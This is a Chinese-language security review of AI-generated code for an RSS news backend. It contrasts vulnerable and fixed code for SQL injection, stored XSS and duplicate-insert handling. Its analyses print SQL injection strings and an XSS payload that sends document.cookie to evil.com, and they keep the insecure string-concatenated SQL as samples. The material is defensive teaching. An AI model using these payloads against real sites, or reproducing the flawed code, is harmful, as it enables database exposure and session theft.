# AI 生成代码审查记录

本文档记录了对 AI (Claude) 生成代码的三处关键安全审查与修正，覆盖 SQL 注入防护、XSS 防护和爬虫健壮性三个维度。

---

## 审查案例一：防范 SQL 注入 — 参数化查询改造

### 涉及模块

- 文件：`backend/src/routes/api.py`
- 功能：资讯列表查询与全文搜索接口

### AI 原始生成代码（存在风险）

```python
@router.get("/news")
async def get_news(
    page: int = Query(1, ge=1),
    size: int = Query(10, ge=1, le=100),
    keyword: Optional[str] = None,
    source: Optional[str] = None,
):
    conn = get_connection()
    cursor = conn.cursor()

    # ❌ AI 生成的字符串拼接方式构建 SQL
    sql = "SELECT * FROM news WHERE 1=1"

    if keyword:
        sql += f" AND (title LIKE '%{keyword}%' OR summary LIKE '%{keyword}%')"
    if source:
        sql += f" AND source = '{source}'"

    sql += f" ORDER BY publish_time DESC LIMIT {size} OFFSET {(page - 1) * size}"

    rows = cursor.execute(sql).fetchall()
    # ...
```

### 我修改后的代码（安全版本）

```python
@router.get("/news")
async def get_news(
    page: int = Query(1, ge=1, description="页码"),
    size: int = Query(10, ge=1, le=100, description="每页条数"),
    keyword: Optional[str] = Query(None, description="全文搜索关键词"),
    source: Optional[str] = Query(None, description="来源筛选"),
    start_date: Optional[str] = Query(None, description="起始日期"),
    end_date: Optional[str] = Query(None, description="结束日期"),
):
    conn = get_connection()
    conn.row_factory = sqlite3.Row
    try:
        params: list = []

        # ✅ 使用参数化查询，所有用户输入通过 ? 占位符传入
        base_sql = """
            SELECT id, title, source, summary, url, publish_time, crawl_time
            FROM news WHERE 1=1
        """
        if keyword:
            base_sql += " AND (title LIKE ? OR summary LIKE ?)"
            pattern = f"%{keyword}%"
            params.extend([pattern, pattern])
        if source:
            base_sql += " AND source = ?"
            params.append(source)
        if start_date:
            base_sql += " AND publish_time >= ?"
            params.append(start_date)
        if end_date:
            base_sql += " AND publish_time <= ?"
            params.append(end_date)

        count_sql = f"SELECT COUNT(*) FROM ({base_sql})"
        total = conn.execute(count_sql, params).fetchone()[0]

        offset = (page - 1) * size
        paginated_sql = f"{base_sql} ORDER BY publish_time DESC LIMIT ? OFFSET ?"
        params.extend([size, offset])

        rows = conn.execute(paginated_sql, params).fetchall()
        # ...
    except sqlite3.OperationalError as e:
        raise HTTPException(status_code=400, detail=f"查询参数错误: {e}")
    finally:
        conn.close()
```

### 安全分析

**漏洞类型：** CWE-89 — SQL 注入 (SQL Injection)

**攻击路径：** 在原始代码中，`keyword` 和 `source` 参数通过 Python f-string 直接拼接进 SQL 语句。攻击者可构造如下请求：

```
GET /api/news?keyword=' OR 1=1; DROP TABLE news; --
```

此时后端执行的 SQL 变为：

```sql
SELECT * FROM news WHERE 1=1 AND (title LIKE '%' OR 1=1; DROP TABLE news; --%'
```

SQLite 默认不支持多语句执行（`execute()` 只执行第一条），但攻击者仍可利用布尔盲注读取任意数据：

```
GET /api/news?keyword=' UNION SELECT sql,2,3,4,5,6,7 FROM sqlite_master --
```

此请求将返回数据库所有表结构，完全绕过业务逻辑。

**修正原理：** 参数化查询（Parameterized Query）将 SQL 结构与用户数据彻底分离。`?` 占位符由 SQLite 驱动在协议层进行转义，用户输入始终被当作纯文本数据而非 SQL 语法，从根本上消除了注入可能。

---

## 审查案例二：防范存储型 XSS — RSS 内容纯净化清洗

### 涉及模块

- 文件：`backend/src/crawler/spider.py`
- 功能：RSS 资讯采集与 HTML 内容清洗

### AI 原始生成代码（存在风险）

```python
import feedparser

def fetch_feed(source: dict) -> list:
    """采集单个 RSS 源"""
    items = []
    resp = httpx.get(source["url"], timeout=15, follow_redirects=True)
    feed = feedparser.parse(resp.text)

    for entry in feed.entries:
        # ❌ AI 直接将 RSS 中的 HTML 原文存入数据库
        summary_raw = getattr(entry, "summary", "") or ""

        items.append({
            "title": getattr(entry, "title", ""),
            "source": source["name"],
            "summary": summary_raw,  # 未经清洗的原始 HTML
            "url": getattr(entry, "link", ""),
        })
    return items
```

### 我修改后的代码（安全版本）

```python
import re
from bs4 import BeautifulSoup

def clean_html(raw_html: Optional[str]) -> str:
    """
    清洗 HTML，移除所有标签，防存储型 XSS
    截断前 500 字作为摘要
    """
    if not raw_html:
        return ""
    # ✅ 使用 BeautifulSoup 解析 DOM，提取纯文本
    soup = BeautifulSoup(raw_html, "lxml")
    text = soup.get_text(separator=" ", strip=True)
    # ✅ 合并多余空白字符
    text = re.sub(r'\s+', ' ', text).strip()
    # ✅ 截断过长内容
    return text[:500]

def fetch_feed(source: Dict) -> List[Dict]:
    """采集单个 RSS 源"""
    items = []
    try:
        resp = httpx.get(source["url"], timeout=15, follow_redirects=True)
        feed = feedparser.parse(resp.text)

        for entry in feed.entries:
            summary_raw = getattr(entry, "summary", "") or getattr(entry, "description", "")
            content_raw = ""
            if hasattr(entry, "content") and entry.content:
                content_raw = entry.content[0].get("value", "")

            # ✅ 所有文本字段均经过 clean_html 清洗
            items.append({
                "title": clean_html(getattr(entry, "title", "")),
                "source": source["name"],
                "summary": clean_html(summary_raw),
                "content": clean_html(content_raw) if content_raw else clean_html(summary_raw),
                "url": getattr(entry, "link", ""),
                "publish_time": normalize_time(getattr(entry, "published", None)),
            })
    except Exception as e:
        print(f"[WARN] 采集 {source['name']} 失败: {e}")

    return items
```

### 安全分析

**漏洞类型：** CWE-79 — 跨站脚本 (Cross-Site Scripting, XSS)

**攻击路径：** RSS 源的 `<description>` 和 `<content:encoded>` 字段允许包含原始 HTML。攻击者若劫持或伪造一个安全资讯 RSS 源，可在其中注入恶意脚本：

```xml
<item>
  <title>Critical RCE in Apache</title>
  <description>
    &lt;img src=x onerror="fetch('https://evil.com/steal?c='+document.cookie)"&gt;
    A new remote code execution vulnerability...
  </description>
</item>
```

在原始代码中，这段 `onerror` 脚本被原样存入数据库。当前端使用 `v-html` 渲染搜索结果高亮时，恶意脚本会在用户浏览器中执行，攻击者可窃取用户 Cookie、伪造操作请求（CSRF）、或重定向至钓鱼页面。

**修正原理：** `BeautifulSoup.get_text()` 方法递归遍历 DOM 树，仅保留文本节点内容，所有 HTML 标签（包括 `<script>`、`<img onerror>`、`<svg onload>` 等）均被彻底剥离。`lxml` 解析器对畸形 HTML 具有容错能力，确保即使 RSS 源格式不规范也能正确提取文本。此为**入库前清洗**策略，从数据源头消除 XSS 隐患。

---

## 审查案例三：爬虫弹性优化 — 唯一性约束与异常静默处理

### 涉及模块

- 文件：`backend/src/crawler/spider.py`（写入逻辑）
- 文件：`backend/src/models/init_db.py`（表结构定义）
- 功能：采集数据入库与去重

### AI 原始生成代码（存在风险）

```python
def save_to_db(items: list):
    """将采集数据写入数据库"""
    conn = get_connection()
    cursor = conn.cursor()

    for item in items:
        # ❌ AI 未做重复检查，直接插入
        cursor.execute("""
            INSERT INTO news (title, source, summary, content, url, publish_time)
            VALUES (?, ?, ?, ?, ?, ?)
        """, (
            item["title"],
            item["source"],
            item["summary"],
            item["content"],
            item["url"],
            item["publish_time"],
        ))

    conn.commit()
    conn.close()
```

配合的建表语句同样存在问题：

```python
# ❌ AI 生成的建表语句未对 url 设置 UNIQUE 约束
cursor.execute("""
    CREATE TABLE IF NOT EXISTS news (
        id          INTEGER PRIMARY KEY AUTOINCREMENT,
        title       TEXT NOT NULL,
        source      TEXT NOT NULL,
        summary     TEXT,
        content     TEXT,
        url         TEXT NOT NULL,        -- 无 UNIQUE 约束
        publish_time TEXT,
        crawl_time  TEXT NOT NULL DEFAULT (datetime('now', 'localtime'))
    )
""")
```

### 我修改后的代码（安全版本）

**建表层 — 数据库层面去重：**

```python
# ✅ url 字段设置 UNIQUE 约束，数据库层面保证唯一性
cursor.execute("""
    CREATE TABLE IF NOT EXISTS news (
        id          INTEGER PRIMARY KEY AUTOINCREMENT,
        title       TEXT    NOT NULL,
        source      TEXT    NOT NULL,
        summary     TEXT,
        content     TEXT,
        url         TEXT    NOT NULL UNIQUE,  -- UNIQUE 约束
        publish_time TEXT,
        crawl_time  TEXT    NOT NULL DEFAULT (datetime('now', 'localtime'))
    )
""")
```

**写入层 — 应用层面容错：**

```python
def save_to_db(items: List[Dict]):
    """参数化查询写入数据库，跳过重复 URL"""
    conn = get_connection()
    cursor = conn.cursor()
    inserted, skipped = 0, 0

    for item in items:
        # ✅ 前置校验：跳过缺少关键字段的异常数据
        if not item["url"] or not item["title"]:
            skipped += 1
            continue
        try:
            # ✅ 参数化查询
            cursor.execute("""
                INSERT INTO news (title, source, summary, content, url, publish_time)
                VALUES (?, ?, ?, ?, ?, ?)
            """, (
                item["title"],
                item["source"],
                item["summary"],
                item["content"],
                item["url"],
                item["publish_time"],
            ))
            inserted += 1
        except sqlite3.IntegrityError:
            # ✅ UNIQUE 冲突时静默跳过，不影响后续数据写入
            skipped += 1
            continue

    conn.commit()
    conn.close()
    print(f"[OK] 写入 {inserted} 条，跳过 {skipped} 条")
```

### 安全分析

**问题类型：** CWE-392 — 未处理错误条件 (Missing Error Handling) + 数据完整性

**原始代码的崩溃场景：** 定时任务每 2 小时执行一次采集，RSS 源通常返回最近 20-50 条资讯。在没有去重机制的情况下，第二次采集必然写入大量重复数据。当 `url` 列无 UNIQUE 约束时，数据库中将出现大量完全重复的记录，导致：

1. 搜索结果重复展示，严重影响用户体验
2. 数据库文件膨胀，查询性能下降
3. 统计数据失真

若后续加上 UNIQUE 约束但未处理异常，`IntegrityError` 将导致整个 `conn.commit()` 回滚，**当批次所有数据（包括不重复的新数据）全部丢失**，定时任务表面上运行正常，实际上数据采集中断。

**修正策略：** 采用"双层防御"架构：

| 层级 | 机制 | 作用 |
|------|------|------|
| 数据库层 | `UNIQUE` 约束 | 保证数据一致性，即使应用层校验被绕过，重复数据也无法入库 |
| 应用层 | `try-except IntegrityError` | 捕获唯一性冲突异常后 `continue`，确保单条重复不影响整批写入 |

此设计保证爬虫在 7×24 小时无人值守运行时，面对网络重试、RSS 缓存返回旧数据、数据源重启后重复推送等场景均能稳定工作。

---

## 审查总结

| 案例 | 漏洞类型 | AI 原始问题 | 修正方式 | 对应评分项 |
|------|---------|------------|---------|-----------|
| 一 | SQL 注入 (CWE-89) | f-string 拼接 SQL | 参数化查询 `?` 占位符 | 代码质量-无 SQL 注入 |
| 二 | 存储型 XSS (CWE-79) | 直接存储 RSS 原始 HTML | BeautifulSoup 入库前清洗 | 代码质量-无 XSS |
| 三 | 异常处理 (CWE-392) | 重复写入无容错 | UNIQUE 约束 + IntegrityError 静默跳过 | 代码质量-模块合理性 |
